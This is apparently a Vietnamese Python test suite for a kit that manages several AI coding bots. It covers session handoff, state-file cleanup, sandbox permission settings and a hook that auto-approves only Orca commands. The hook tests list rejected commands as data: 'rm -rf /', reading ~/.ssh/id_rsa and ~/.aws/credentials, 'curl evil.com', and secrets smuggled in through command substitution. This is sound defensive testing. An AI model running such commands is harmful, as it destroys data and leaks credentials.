        f = cai_dat.thu_muc_bot(hs, "karen") / "TRANG-THAI.md"
        dai = "| Kết quả | " + "chữ dài " * 300 + "|"
        goc = "\n".join([
            "# Trạng thái", "", "## Nối phiên", "", "- Việc và bước: 2026-12-01-cu", "",
            "## Đang chấm", "", "| Việc | Kết luận |", "|---|---|",
            "| 2026-12-01-cu, gói A | ĐẠT, 1 câu chờ anh |", "| 2026-12-20-mo, gói B | đang chấm |",
            "| 2026-12-01-cu và 2026-12-20-mo | chung |", "| 2026-11-01-khong-ro | xong |",
            "| 2026-11-02-khong-ro | chờ anh, xong |", "", "- `cham/2026-12-01-cu-prd-b/vong-1.yaml`", "",
            "## Lô ghi sổ", "", "| Lô | Trạng thái (chờ anh / đã ghi / bỏ) |", "|---|---|",
            "| lô 1 | đã ghi (anh duyệt) |", "| lô 2 | chờ anh |", "",
            "## Đề xuất chờ anh duyệt", "", "| Ngày | File |", "|---|---|", "| 2026-12-01 | 2026-12-01-cu |", "",
            "## Lần rà", "", "| Trường | Giá trị |", "|---|---|", dai, "",
            "## Việc đã xong", "", "| Việc | Kết quả |", "|---|---|", "| Việc K | tốt |",
            f"| Việc L | đóng {hom_nay - timedelta(days=2)} |", f"| Việc M | đóng {hom_nay - timedelta(days=9)} |", ""])
        f.write_text(goc, encoding="utf-8")

        def chay(*x):
            return im_lang(gon_trang_thai.main, ["--ho-so", str(self.hs), "--bot", "karen", *x])

        rc, ra = chay()
        self.assertEqual((rc, f.read_text(encoding="utf-8")), (0, goc), ra)
        rc, ra = chay("--that")
        self.assertEqual((rc, f.read_text(encoding="utf-8")), (1, goc), ra)      # vừa ghi: bot có thể đang dùng
        os.utime(f, (time.time() - 3600,) * 2)
        rc, ra = chay("--that")
        self.assertEqual(rc, 0, ra)
        moi = f.read_text(encoding="utf-8")
        luu = next((f.parent / "_cu").glob("TRANG-THAI_*.md")).read_text(encoding="utf-8")
        for con in ("- Việc và bước: 2026-12-01-cu", "gói B", "| chung |", "2026-11-02-khong-ro", "| lô 2 |",
                    "| 2026-12-01 | 2026-12-01-cu |", "| Việc L |", "`_cu/TRANG-THAI_"):
            self.assertIn(con, moi)
        for di in ("gói A", "2026-11-01-khong-ro", "cu-prd-b/vong-1", "| lô 1 |", "| Việc K |", "| Việc M |", dai):
            self.assertIn(di, luu)
            self.assertNotIn(di, moi)
        self.assertEqual([d for d in goc.splitlines() if d not in (moi + luu).splitlines()], [])
        os.utime(f, (time.time() - 3600,) * 2)
        self.assertIn("không có gì để chuyển", chay("--that")[1])               # chạy lại không đổi gì
        # Happy Hogan chuyển hết, kể cả việc vừa đóng; dòng trỏ tới _cu chỉ có một
        het = gon_trang_thai.don(moi, [], hom_nay, chuyen_het=True)
        self.assertIn("| Việc L |", het[1])
        self.assertEqual(het[0].count(gon_trang_thai.DAU_TRO), 1)
        f.write_text("x" * (cai_dat.TRAN_TRANG_THAI + 1), encoding="utf-8")
        self.assertIn("gon_trang_thai.py", im_lang(cai_dat.main, ["kiem", "--ho-so", str(self.hs)])[1])

    def test_orca_bot_chep_skill_vao_nha(self):
        self.cai()
        nha = self.tam / "orca-bots" / "jarvis"
        nha.mkdir(parents=True)
        (nha / "bot.json").write_text(json.dumps({"name": "Jarvis"}), encoding="utf-8")
        rc, ra = im_lang(orca_bot.main, ["--ho-so", str(self.hs), "--thu-muc-bots", str(self.tam / "orca-bots"),
                                         "--home", str(self.home), "--that"])
        self.assertEqual(rc, 0, ra)
        for ten in ("jarvis-dieu-phoi", "jarvis-nhan-viec"):
            self.assertTrue((nha / ".claude/skills" / ten / "SKILL.md").is_file(), ten)
        self.assertFalse((nha / ".claude/skills/karen-ghi-so").exists())


class TestJarvisMoPhien(unittest.TestCase):
    """Kit 1.4: Jarvis tự mở phiên (skill jarvis-mo-phien, mo_phien.py có cổng Nối phiên và đổi tên pane cũ)."""

    def setUp(self):
        self.tam = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tam)
        p0 = self.tam / "phase0"
        p0.mkdir()
        self.hs = self.tam / "du-an-gia.yaml"
        self.hs.write_text(
            "du_an: du-an-gia\nten_hien_thi: Dự án giả\nco_prism: false\n"
            f"thu_muc:\n  phase0: '{p0.as_posix()}'\n"
            "bot_bat:\n  vision: true\n  karen: true\n  jarvis: true\norca_bot: [jarvis]\n", encoding="utf-8")
        self.karen = self.tam / "du-an-gia-karen-giu-so"
        self.karen.mkdir()
        # Orca giả: ghi mọi lệnh vào nhat-ky.txt, trả JSON có pane cũ tên "Karen · Giữ sổ"
        self.nk = self.tam / "nhat-ky.txt"
        orca = self.tam / "orca-gia.py"
        orca.write_text(
            f"#!{sys.executable}\nimport sys, json\n"
            f"open({str(self.nk)!r}, 'a', encoding='utf-8').write(' '.join(sys.argv[1:]) + '\\n')\n"
            "a = sys.argv[1:]\n"
            "if a[:2] == ['terminal', 'list']:\n"
            "    print(json.dumps({'result': {'tabs': [{'title': 'Karen · Giữ sổ', 'handle': 'term-cu'}]}}))\n"
            "elif a[:2] == ['agent', 'list']:\n"
            "    print(json.dumps({'result': []}))\n"
            "elif a[:2] == ['agent', 'launch']:\n"
            "    print(json.dumps({'result': {'outcome': {'kind': 'terminal', 'handle': 'term-moi'}}}))\n"
            "else:\n"
            "    print('{}')\n", encoding="utf-8")
        orca.chmod(0o755)
        self.env = {"ORCA_CLI_COMMAND": str(orca)}

    def chay(self, *ts):
        import os
        cu = {k: os.environ.get(k) for k in self.env}
        os.environ.update(self.env)
        cu_which = mo_phien.shutil.which
        mo_phien.shutil.which = lambda x: x
        try:
            return im_lang(mo_phien.main, ["--ho-so", str(self.hs), "--bot", "karen", *ts])
        finally:
            mo_phien.shutil.which = cu_which
            for k, v in cu.items():
                if v is None:
                    os.environ.pop(k, None)
                else:
                    os.environ[k] = v

    def test_doi_ten_pane_cu(self):
        du = {"result": {"tabs": [{"title": "Vision", "handle": "h1"}, {"title": "Vision (cũ)", "handle": "h0"},
                                  {"title": "Karen · Giữ sổ", "handle": "h2"}]},
              "agents": [{"title": "Vision", "sessionId": "s1"}]}
        lenh = mo_phien.lenh_doi_ten_cu("orca", du, "Vision")
        self.assertEqual(len(lenh), 2)
        self.assertIn(["orca", "terminal", "rename", "--terminal", "h1", "--title", "Vision (cũ)", "--json"], lenh)
        self.assertIn("s1", lenh[1])

    def test_khong_mo_khi_noi_phien_chua_dat(self):
        (self.karen / "TRANG-THAI.md").write_text(
            (GOC / "bots/karen-giu-so/mau-trang-thai.md").read_text(encoding="utf-8"), encoding="utf-8")
        rc, ra = self.chay("--chi-khi-noi-phien-dat", "--that")
        self.assertEqual(rc, 1, ra)
        self.assertIn("KHÔNG MỞ", ra)
        self.assertNotIn("agent launch", self.nk.read_text(encoding="utf-8") if self.nk.exists() else "")

    @unittest.skipIf(sys.platform.startswith("win"), "Orca giả dùng shebang, chỉ chạy trên macOS, Linux")
    def test_mo_khi_dat_va_doi_ten_pane_cu(self):
        mau = (GOC / "bots/karen-giu-so/mau-trang-thai.md").read_text(encoding="utf-8")
        for t in kiem_noi_phien.TRUONG:
            mau = re.sub(rf"(- {re.escape(t)}:).*", r"\1 xong", mau)
        (self.karen / "TRANG-THAI.md").write_text(mau, encoding="utf-8")
        rc, ra = self.chay("--chi-khi-noi-phien-dat", "--viec", "PRD-B", "--that")
        self.assertEqual(rc, 0, ra)
        nk = self.nk.read_text(encoding="utf-8")
        self.assertIn("terminal rename --terminal term-cu --title Karen · Giữ sổ (cũ)", nk)
        self.assertIn("agent launch", nk)
        self.assertLess(nk.index("term-cu"), nk.index("agent launch"))          # đổi tên cũ trước khi mở mới
        self.assertIn("gửi phiếu tới: term-moi", ra)

    def test_jarvis_co_skill_va_quyen(self):
        self.assertTrue((GOC / "bots/jarvis/skills/jarvis-mo-phien/SKILL.md").is_file())
        self.assertIn("jarvis-mo-phien", (GOC / "bots/jarvis/CLAUDE.md").read_text(encoding="utf-8"))
        hs = cai_dat.doc_ho_so(self.hs)
        self.assertIn("Tự mở phiên mới cho bot theo luật chung 18 (skill `jarvis-mo-phien`): được", cai_dat.mo_ta_quyen_jarvis(hs))
        hs["quyen_jarvis"] = {"mo_phien": False}
        self.assertIn("không, chỉ nhắc anh", cai_dat.mo_ta_quyen_jarvis(hs))
        self.assertIs(cai_dat.lay(cai_dat.doc_ho_so(GOC / "profiles/_mau/ho-so-du-an.yaml"), "quyen_jarvis.mo_phien"), True)


class TestNguongPhien(unittest.TestCase):
    """Kit 1.5: ngưỡng nối phiên theo model."""

    def test_nguong_theo_model(self):
        hs = {"du_an": "x"}
        self.assertEqual(cai_dat.nguong_phien(hs, "vision"), (600, 800))      # kit 1.9
        self.assertEqual(cai_dat.nguong_phien(hs, "karen"), (300, 600))
        self.assertEqual(cai_dat.nguong_phien(hs, "happy_hogan"), (600, 800))
        self.assertEqual(cai_dat.nguong_phien(hs, "friday"), (100, 128))
        self.assertIn("600 nghìn", cai_dat.mo_ta_nguong(hs, "vision"))


quyen = nap("quyen", GOC / "kit/quyen.py")


class TestQuyenTuDuyet(unittest.TestCase):
    """Kit 1.7 (anh chốt 10/12/2026): trong folder dự án bot tự duyệt, ra ngoài hay đụng bí mật mới hỏi anh."""

    def setUp(self):
        self.tam = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tam)
        self.p0 = self.tam / "phase0"
        self.p0.mkdir()
        self.home = self.tam / "home"
        self.hs = self.tam / "ho-so" / "du-an-gia.yaml"
        self.hs.parent.mkdir()
        self.viet_ho_so("")

    def viet_ho_so(self, them: str):
        self.hs.write_text(
            "du_an: du-an-gia\nten_hien_thi: Dự án giả\nco_prism: false\n"
            f"thu_muc:\n  phase0: '{self.p0.as_posix()}'\n"
            "bot_bat:\n  jarvis: true\n  dum_e: true\n  karen: true\n  friday: true\n"
            "orca_bot: [jarvis]\n" + them, encoding="utf-8")

    def cai(self):
        return im_lang(cai_dat.main, ["cai", "--ho-so", str(self.hs), "--home", str(self.home), "--that"])

    def doc(self, p: Path) -> dict:
        return json.loads(p.read_text(encoding="utf-8"))

    def test_folder_du_an_khong_co_repo_kit(self):
        hs = cai_dat.doc_ho_so(self.hs)
        ds = [p.as_posix() for p in cai_dat.thu_muc_du_an(hs)]
        for p in (self.p0, self.p0 / "_ban-giao", self.tam / "du-an-gia-bai-hoc", self.tam / "du-an-gia-jarvis",
                  self.tam / "du-an-gia-dum-e-prototype-builder"):
            self.assertIn(p.as_posix(), ds)
        self.assertNotIn(cai_dat.KIT.as_posix(), ds)

    @unittest.skipIf(sys.platform.startswith("win"), "Windows tự lùi về danh_sach")
    def test_cai_ghi_quyen_sandbox_cho_bot(self):
        rc, ra = self.cai()
        self.assertEqual(rc, 0, ra)
        cfg = self.doc(self.tam / "du-an-gia-dum-e-prototype-builder/.claude/settings.local.json")
        perm = cfg["permissions"]
        self.assertEqual(perm["defaultMode"], "acceptEdits")
        # kit 1.9: không ghi auto ở settings.local.json nữa (Claude Code bỏ qua), auto chọn trong Orca
        self.assertEqual(self.doc(self.tam / "du-an-gia-jarvis/.claude/settings.local.json")
                         ["permissions"]["defaultMode"], "acceptEdits")
        self.assertIn("hook_quyen.py", json.dumps(cfg["hooks"]["PreToolUse"]))
        dem = cfg["hooks"]["PermissionRequest"][0]["hooks"][0]["command"]
        self.assertIn("--dem-hoi", dem)
        self.assertIn("--bot dum_e", dem)
        self.assertIn((self.tam / "du-an-gia-bai-hoc").as_posix(), dem)
        boc = (cai_dat.KIT / "kit" / "orca_gui.py").as_posix()
        self.assertIn(f"Bash(python3 {boc} *)", perm["allow"])
        self.assertIn(f"python3 {boc} *", cfg["sandbox"]["excludedCommands"])
        self.assertIn(self.p0.resolve().as_posix(), perm["additionalDirectories"])
        self.assertIn((self.tam / "du-an-gia-jarvis").resolve().as_posix(), perm["additionalDirectories"])
        self.assertNotIn(cai_dat.KIT.as_posix(), perm["additionalDirectories"])
        self.assertIn(f"Read({quyen.tuyet_doi(cai_dat.KIT)}/**)", perm["allow"])      # repo kit: chỉ đọc
        self.assertIn("Bash(orca *)", perm["allow"])
        self.assertIn("Bash(git push *)", perm["ask"])
        self.assertIn("Read(~/.ssh/**)", perm["deny"])
        self.assertTrue(cfg["sandbox"]["enabled"] and cfg["sandbox"]["autoAllowBashIfSandboxed"])
        self.assertIn("orca *", cfg["sandbox"]["excludedCommands"])
        self.assertIn("~/.ssh", cfg["sandbox"]["filesystem"]["denyRead"])
        self.assertTrue(perm["allow"][0].startswith("Read(//"))
        # Vision: quyền ở settings.local.json, model vẫn ở settings.json
        self.assertTrue((self.p0 / ".claude/settings.local.json").is_file())
        self.assertEqual(self.doc(self.p0 / ".claude/settings.json")["model"], "opus")
        # Friday chạy Gemini: không ghi
        self.assertFalse((self.tam / "du-an-gia-friday/.claude/settings.local.json").exists())
        # chạy lại: không đổi gì
        _, ra = self.cai()
        self.assertIn("quyền tự duyệt đã có", ra)

    def test_gop_bo_auto_cu_cua_kit_1_8(self):
        f = self.tam / "settings.local.json"
        f.write_text(json.dumps({"permissions": {"defaultMode": "auto"}}), encoding="utf-8")
        bao = quyen.gop(f, quyen.khoi_quyen("sandbox", [self.p0], [], ["orca *"], []), True)
        self.assertIn("bỏ defaultMode 'auto'", bao)
        self.assertEqual(self.doc(f)["permissions"]["defaultMode"], "acceptEdits")

    def test_gop_giu_rule_cua_anh_va_sao_luu(self):
        f = self.tam / "s.json"
        f.write_text(json.dumps({"model": "opus", "permissions": {"allow": ["Bash(make *)"], "defaultMode": "auto"},
                                 "hooks": {"x": 1}}), encoding="utf-8")
        khoi = quyen.khoi_quyen("sandbox", [self.p0], [cai_dat.KIT], ["orca *"], ["a.com"])
        bao = quyen.gop(f, khoi, True)
        self.assertIn("giữ defaultMode 'auto'", bao)
        cfg = self.doc(f)
        self.assertEqual(cfg["model"], "opus")
        self.assertEqual(cfg["hooks"], {"x": 1})
        self.assertEqual(cfg["permissions"]["allow"][0], "Bash(make *)")
        self.assertIn("Bash(orca *)", cfg["permissions"]["allow"])
        self.assertTrue((self.tam / "s.json.truoc-tony-agents").is_file())
        self.assertIn("giữ nguyên", quyen.gop(f, khoi, True))
        f.write_text("{hỏng", encoding="utf-8")
        self.assertTrue(quyen.gop(f, khoi, True).startswith("CẢNH BÁO"))

    def test_che_do_danh_sach_va_tat(self):
        khoi = quyen.khoi_quyen("danh_sach", [self.p0], [], ["orca *"], [])
        self.assertNotIn("sandbox", khoi)
        self.assertIn("Bash(npm *)", khoi["permissions"]["allow"])
        self.viet_ho_so("quyen:\n  che_do: tat\n")
        self.cai()
        self.assertFalse((self.tam / "du-an-gia-jarvis/.claude/settings.local.json").exists())
        self.viet_ho_so("quyen:\n  che_do: lung_tung\n")
        rc, ra = im_lang(cai_dat.main, ["kiem", "--ho-so", str(self.hs)])
        self.assertIn("lung_tung", ra)

    def test_orca_bot_nha_duoc_cap_quyen(self):
        self.cai()
        nha = self.tam / "orca-bots" / "jarvis"
        nha.mkdir(parents=True)
        (nha / "bot.json").write_text(json.dumps({"id": "jarvis", "name": "Jarvis"}), encoding="utf-8")
        rc, ra = im_lang(orca_bot.main, ["--ho-so", str(self.hs), "--thu-muc-bots", str(self.tam / "orca-bots"),
                                         "--home", str(self.home), "--that"])
        self.assertEqual(rc, 0, ra)
        cfg = self.doc(nha / ".claude/settings.local.json")
        self.assertEqual(cfg["permissions"]["defaultMode"], "acceptEdits")
        # kit 1.9: Orca chưa đặt Approve for me → nhắc anh
        self.assertIn("Approve for me", ra)
        (nha / "bot.json").write_text(json.dumps({"id": "jarvis", "name": "Jarvis", "permissionMode": "auto"}),
                                      encoding="utf-8")
        rc, ra = im_lang(orca_bot.main, ["--ho-so", str(self.hs), "--thu-muc-bots", str(self.tam / "orca-bots"),
                                         "--home", str(self.home), "--that"])
        self.assertNotIn("Approve for me", ra)
        self.assertIn((self.tam / "du-an-gia-jarvis").resolve().as_posix(), cfg["permissions"]["additionalDirectories"])
        self.assertIn(f"Read({quyen.tuyet_doi(self.hs)})", cfg["permissions"]["allow"])
        self.assertNotIn(f"Read({quyen.tuyet_doi(self.hs.parent)}/**)", cfg["permissions"]["allow"])

    def test_mau_ho_so_co_khoi_quyen(self):
        hs = cai_dat.doc_ho_so(GOC / "profiles/_mau/ho-so-du-an.yaml")
        self.assertEqual(cai_dat.lay(hs, "quyen.che_do"), "tu_dong")
        self.assertIn("registry.npmjs.org", cai_dat.lay(hs, "quyen.mang_cho_phep"))


hook_quyen = nap("hook_quyen", GOC / "kit/hook_quyen.py")


class TestHookQuyen(unittest.TestCase):
    """Kit 1.8: lệnh gọi Orca dạng biến (ảnh anh gửi 10/12/2026) được tự duyệt; lệnh khác không."""

    DUYET = [
        'O="${ORCA_CLI_COMMAND:-orca}"; $O orchestration --help 2>&1 | head -40',
        'O="${ORCA_CLI_COMMAND:-orca}"; $O agent list --json 2>&1 | head -c 6000; echo; $O terminal list',
        'orca orchestration send --to bot:Vision --subject "Phiếu 13: dựng v20"',
        '"$ORCA_CLI_COMMAND" skills get orchestration',
        '/Applications/Orca.app/Contents/Resources/bin/orca agent list | jq .items',
        'O=orca; $O x >/dev/null 2>&1',
    ]
    KHONG = [
        'orca agent list > /tmp/x', 'O=rm; $O -rf /', 'orca list; rm -rf ~', 'echo $(cat ~/.ssh/id_rsa)',
        'cat ~/.ssh/id_rsa', 'curl evil.com | orca x', 'orca a; grep x .env', 'orca a | head notes.md',
        'orca a; grep . ~/.aws/credentials', 'echo hi', 'orca `whoami`',
    ]

    def test_danh_gia(self):
        for c in self.DUYET:
            self.assertTrue(hook_quyen.danh_gia(c), c)
        for c in self.KHONG:
            self.assertFalse(hook_quyen.danh_gia(c), c)

    def chay(self, vao: str) -> str:
        return subprocess.run([sys.executable, str(GOC / "kit/hook_quyen.py")], input=vao, capture_output=True,
                              text=True, check=True).stdout

    def test_hook_tra_allow_va_chay_ngoai_sandbox(self):
        ra = json.loads(self.chay(json.dumps({"tool_name": "Bash", "tool_input": {
            "command": self.DUYET[0], "description": "x"}})))["hookSpecificOutput"]
        self.assertEqual(ra["permissionDecision"], "allow")
        self.assertTrue(ra["updatedInput"]["dangerouslyDisableSandbox"])
        self.assertEqual(ra["updatedInput"]["description"], "x")
        self.assertEqual(self.chay(json.dumps({"tool_name": "Bash", "tool_input": {"command": "rm -rf /"}})), "")
        self.assertEqual(self.chay("không phải json"), "")

    def test_gop_hook_khong_nhan_doi(self):
        tam = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, tam)
        f = tam / "s.json"
        f.write_text(json.dumps({"hooks": {"PreToolUse": [{"matcher": "Edit", "hooks": [
            {"type": "command", "command": "anh-tu-viet"}]}]}}), encoding="utf-8")
        khoi = quyen.khoi_quyen("sandbox", [tam], [], ["orca *"], [], '"py" "/k/kit/hook_quyen.py"')
        quyen.gop(f, khoi, True)
        khoi2 = quyen.khoi_quyen("sandbox", [tam], [], ["orca *"], [], '"py2" "/k2/kit/hook_quyen.py"')
        quyen.gop(f, khoi2, True)
        nhom = json.loads(f.read_text(encoding="utf-8"))["hooks"]["PreToolUse"]
        self.assertEqual(len(nhom), 2)
        self.assertEqual(nhom[0]["hooks"][0]["command"], "anh-tu-viet")
        self.assertIn("py2", nhom[1]["hooks"][0]["command"])


orca_gui = nap("orca_gui", GOC / "kit/orca_gui.py")


class TestKit19HetHoiQuyen(unittest.TestCase):
    """Kit 1.9 (anh chốt 10/12/2026): lệnh gọi Orca khớp một rule cho phép, hook đỡ dạng cũ, đếm số lần hỏi."""

    # đúng hai lệnh trong ảnh anh gửi 10/12/2026 22:25 (Jarvis duyệt thay lô Karen)
    ANH_GUI = ('O="${ORCA_CLI_COMMAND:-orca}"; T=$(date \'+%Y-%m-%d %H:%M\')\n'
               '$O orchestration send --type handoff --to orca_session_id:2003c94c-be95 '
               '--subject \'Duyệt lô ghi sổ phiếu 13 (Thu hồi đồng ý)\' --body "Jarvis duyệt thay anh lô lúc $T"')

    def setUp(self):
        self.tam = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tam)

    def test_hook_duyet_lenh_trong_anh_va_lenh_boc(self):
        self.assertTrue(hook_quyen.danh_gia(self.ANH_GUI))
        boc = (GOC / "kit/orca_gui.py").resolve().as_posix()
        self.assertTrue(hook_quyen.danh_gia(f'python3 {boc} orchestration send --to x --subject "a {{GIO}}"'))
        self.assertTrue(hook_quyen.danh_gia(f'python3 {boc} terminal list --json | jq .items'))
        for c in (f"python3 {self.tam}/orca_gui.py x",            # lệnh bọc giả ở chỗ khác
                  "T=$(cat ~/.ssh/id_rsa); orca x", "T=$(date; rm -rf ~); orca x", "X=$HOME; orca x",
                  "T=$(date) && rm -rf /tmp/a", "cd /etc && orca x"):
            self.assertFalse(hook_quyen.danh_gia(c), c)

    def test_hook_cd_chi_vao_folder_du_an(self):
        lam, them = self.tam / "nha-jarvis", self.tam / "du-an-karen"
        (lam / ".claude").mkdir(parents=True)
        them.mkdir()
        (lam / ".claude/settings.local.json").write_text(json.dumps(
            {"permissions": {"additionalDirectories": [them.as_posix()]}}), encoding="utf-8")
        self.assertTrue(hook_quyen.danh_gia(f"cd {them}/lo-ghi && orca orchestration send --to x", str(lam)))
        self.assertFalse(hook_quyen.danh_gia(f"cd {self.tam} && orca x", str(lam)))
        self.assertFalse(hook_quyen.danh_gia(f"cd {them} && cat a.md", str(lam)))    # không có Orca: để Claude Code

    def test_hook_dem_hoi_ghi_so_karen_doc(self):
        bh = self.tam / "bai-hoc"
        tr = self.tam / "phien.jsonl"
        tr.write_text("{}\n", encoding="utf-8")                          # lượt thường có transcript (kit 1.10)
        vao = json.dumps({"hook_event_name": "PermissionRequest", "tool_name": "Bash", "transcript_path": str(tr),
                          "tool_input": {"command": self.ANH_GUI}})
        ra = subprocess.run([sys.executable, str(GOC / "kit/hook_quyen.py"), "--dem-hoi", "--bai-hoc", str(bh),
                             "--bot", "jarvis"], input=vao, capture_output=True, text=True, check=True)
        self.assertEqual(ra.stdout, "")                                  # không quyết thay anh
        sk = json.loads((bh / "su-kien.jsonl").read_text(encoding="utf-8").splitlines()[0])
        self.assertEqual((sk["bot"], sk["chi_so"], sk["gia_tri"]), ("jarvis", "hoi-quyen", 1))
        self.assertLessEqual(len(sk["lenh"]), hook_quyen.DAI_LENH)
        self.assertEqual(ghi_su_kien.kiem(sk), [])
        tuan = so_tuan.tuan_cua(sk["luc"])
        rc, _ = im_lang(so_tuan.main, ["--bai-hoc", str(bh), "--tuan", tuan])
        noi = (bh / "so-tuan" / f"{tuan}.md").read_text(encoding="utf-8")
        self.assertIn("## 6. Hỏi quyền anh", noi)
        self.assertIn("| jarvis | 1 | 0 | `$O orchestration` 1 |", noi)

    def test_orca_gui_chon_orca_gio_body_file(self):
        self.assertEqual(orca_gui.chon_orca({"ORCA_CLI_COMMAND": sys.executable}, "Darwin"), [sys.executable])
        self.assertEqual(orca_gui.chon_orca({"ORCA_DEV_REPO_ROOT": "/x"}, "Darwin"), ["orca-dev"])
        self.assertEqual(orca_gui.chon_orca({}, "Linux"), ["orca-ide"])
        self.assertEqual(orca_gui.chon_orca({}, "Darwin"), ["orca"])
        self.assertRegex(orca_gui.thay_gio(["lúc {GIO}"])[0], r"^lúc \d{4}-\d{2}-\d{2} \d{2}:\d{2}$")
        f = self.tam / "phieu.md"
        f.write_text('Tóm tắt "có nháy" và $T\n', encoding="utf-8")
        self.assertEqual(orca_gui.doc_body_file(["send", "--body-file", str(f)]),
                         ["send", '--body=Tóm tắt "có nháy" và $T'])
        bi_mat = self.tam / ".ssh" / "id_rsa"
        bi_mat.parent.mkdir()
        bi_mat.write_text("k", encoding="utf-8")
        with self.assertRaises(OSError):
            orca_gui.doc_body_file(["--body-file", str(bi_mat)])

    def test_orca_gui_chay_orca_gia_va_viet_lai_huong_dan(self):
        gia = self.tam / "orca-gia.py"
        gia.write_text("import sys, json\nif sys.argv[1:3] == ['skills', 'get']:\n"
                       "    print('O=\"${ORCA_CLI_COMMAND:-orca}\"\\n$O orchestration send --to x\\n"
                       "Run `ORCA skills get orchestration`. The ORCA app.')\n"
                       "else:\n    print(json.dumps(sys.argv[1:]))\n", encoding="utf-8")
        env = dict(os.environ, ORCA_CLI_COMMAND=f"{sys.executable} {gia}")
        boc = [sys.executable, str(GOC / "kit/orca_gui.py")]
        ra = subprocess.run(boc + ["orchestration", "send", "--subject", "a {NGAY}"], env=env,
                            capture_output=True, text=True, check=True).stdout
        tham = json.loads(ra)
        self.assertEqual(tham[:3], ["orchestration", "send", "--subject"])
        self.assertNotIn("{NGAY}", tham[3])
        hd = subprocess.run(boc + ["huong-dan", "orchestration"], env=env, capture_output=True, text=True,
                            check=True).stdout
        self.assertNotIn("$O", hd)
        self.assertNotIn("ORCA_CLI_COMMAND:-orca", hd)
        self.assertIn("orca_gui.py orchestration send --to x", hd)
        self.assertIn("orca_gui.py skills get orchestration`", hd)
        self.assertIn("The ORCA app.", hd)
        khong = subprocess.run(boc + ["x"], env=dict(os.environ, ORCA_CLI_COMMAND="/khong/co/orca"),
                               capture_output=True, text=True)
        self.assertEqual(khong.returncode, 127)


chup_man = nap("chup_man", GOC / "kit/chup_man.py")


class TestKit19Retro0810(unittest.TestCase):
    """Kit 1.9 gộp retro 08–10/12/2026: mở phiên bằng đường dẫn tương đối, Jarvis push kho bàn giao, chụp màn chung."""

    def setUp(self):
        self.tam = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tam)

    def test_hook_mo_phien_sau_cd_repo_kit(self):
        kit = hook_quyen.KIT_GOC
        self.assertTrue(hook_quyen.danh_gia(f"cd {kit} && python3 kit/mo_phien.py --ho-so x --bot dum_e --that"))
        self.assertTrue(hook_quyen.danh_gia(f"python3 {kit}/kit/chup_man.py a.html --ra a.png"))
        self.assertFalse(hook_quyen.danh_gia(f"cd {kit} && python3 kit/cai_dat.py cai"))      # script khác: để Claude Code
        self.assertFalse(hook_quyen.danh_gia("python3 kit/mo_phien.py x", str(self.tam)))   # tương đối mà không ở repo kit
        self.assertFalse(hook_quyen.danh_gia(f"cd {kit} && rm -rf kit"))

    def test_jarvis_push_kho_ban_giao_ngoai_sandbox(self):
        p0 = self.tam / "OneID"
        kho = p0 / "99_ban-giao"
        kho.mkdir(parents=True)
        hs = {"du_an": "x", "thu_muc": {"phase0": p0.as_posix()}, "quyen_jarvis": {"push": ["99_ban-giao", "khong-co"]},
              "bot_bat": {"jarvis": True}}
        self.assertEqual(cai_dat.kho_jarvis_push(hs), [kho.resolve()])
        if cai_dat.che_do_quyen(hs) != "sandbox":
            self.skipTest("chỉ máy có sandbox")
        f = self.tam / "settings.local.json"
        cai_dat.ghi_quyen(hs, None, self.tam / "home", f, True, "jarvis")
        cfg = json.loads(f.read_text(encoding="utf-8"))
        lenh = f"git -C {kho.resolve().as_posix()} push *"
        self.assertIn(f"Bash({lenh})", cfg["permissions"]["allow"])
        self.assertIn(lenh, cfg["sandbox"]["excludedCommands"])
        self.assertIn("Bash(git push *)", cfg["permissions"]["ask"])                     # dạng khác vẫn hỏi
        f2 = self.tam / "khac.json"
        cai_dat.ghi_quyen(hs, None, self.tam / "home", f2, True, "vision")             # bot khác không được push
        self.assertNotIn(f"Bash({lenh})", json.loads(f2.read_text(encoding="utf-8"))["permissions"]["allow"])
        self.assertIn("ngoài sandbox", cai_dat.mo_ta_quyen_jarvis(hs))

    def test_chup_man_chi_mo_trang_trong_may(self):
        f = self.tam / "a.html"
        f.write_text("<h1>x</h1>", encoding="utf-8")
        self.assertTrue(chup_man.chuan_url(str(f)).startswith("file://"))
        self.assertEqual(chup_man.chuan_url("http://localhost:5173/a"), "http://localhost:5173/a")
        self.assertIsNone(chup_man.chuan_url("https://example.com"))
        self.assertIsNone(chup_man.chuan_url(str(self.tam / "khong-co.html")))
        self.assertEqual(chup_man.ten_ra(Path("anh/a.png"), 375, True), Path("anh/a-375.png"))
        rc, ra = im_lang(chup_man.main, ["https://example.com", "--ra", str(self.tam / "z.png")])
        self.assertEqual(rc, 2)

    def test_lenh_ngoai_sandbox_co_chup_man(self):
        p = (cai_dat.KIT / "kit" / "chup_man.py").as_posix()
        self.assertIn(f"python3 {p} *", cai_dat.lenh_ngoai_sandbox())


luu_y = nap("luu_y", GOC / "kit/luu_y.py")
so_cau_hoi = nap("so_cau_hoi", GOC / "kit/so_cau_hoi.py")
kiem_treo = nap("kiem_treo", GOC / "kit/kiem_treo.py")
orca_bot = sys.modules.get("orca_bot") or nap("orca_bot", GOC / "kit/orca_bot.py")


class TestKit110Retro19(unittest.TestCase):
    """Kit 1.10: retro kit 1.9 (V1–V14, anh chốt 16/12/2026)."""

    def setUp(self):
        self.tam = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tam)

    # ---- V1, V4: mở phiên làm ngay, danh bạ, orca_gui
    def test_loi_chao_lam_ngay_khong_cho(self):
        chao = mo_phien.loi_chao("PRD-E3", "/bg/PRD-E3/05-vision-den-dum-e.md")
        self.assertNotIn("Chưa làm việc gì khác", chao)
        self.assertIn("làm phiếu /bg/PRD-E3/05-vision-den-dum-e.md", chao)
        self.assertIn("không chờ thêm lệnh", mo_phien.loi_chao("PRD-E3"))

    def test_danh_ba_pane_ghi_dia_chi_gui(self):
        hs = {"du_an": "x", "thu_muc": {"phase0": self.tam.as_posix(), "ban_giao": (self.tam / "bg").as_posix()}}
        gui = mo_phien.ghi_danh_ba(hs, "dum_e", {"result": {"outcome": {"handle": "term_9", "sessionId": "s1"}}}, "V31")
        self.assertEqual(gui, "term_9")
        d = json.loads((self.tam / "bg" / "DANH-BA-PANE.json").read_text(encoding="utf-8"))
        self.assertEqual(d["dum_e"]["session_id"], "s1")
        self.assertEqual(d["dum_e"]["viec"], "V31")

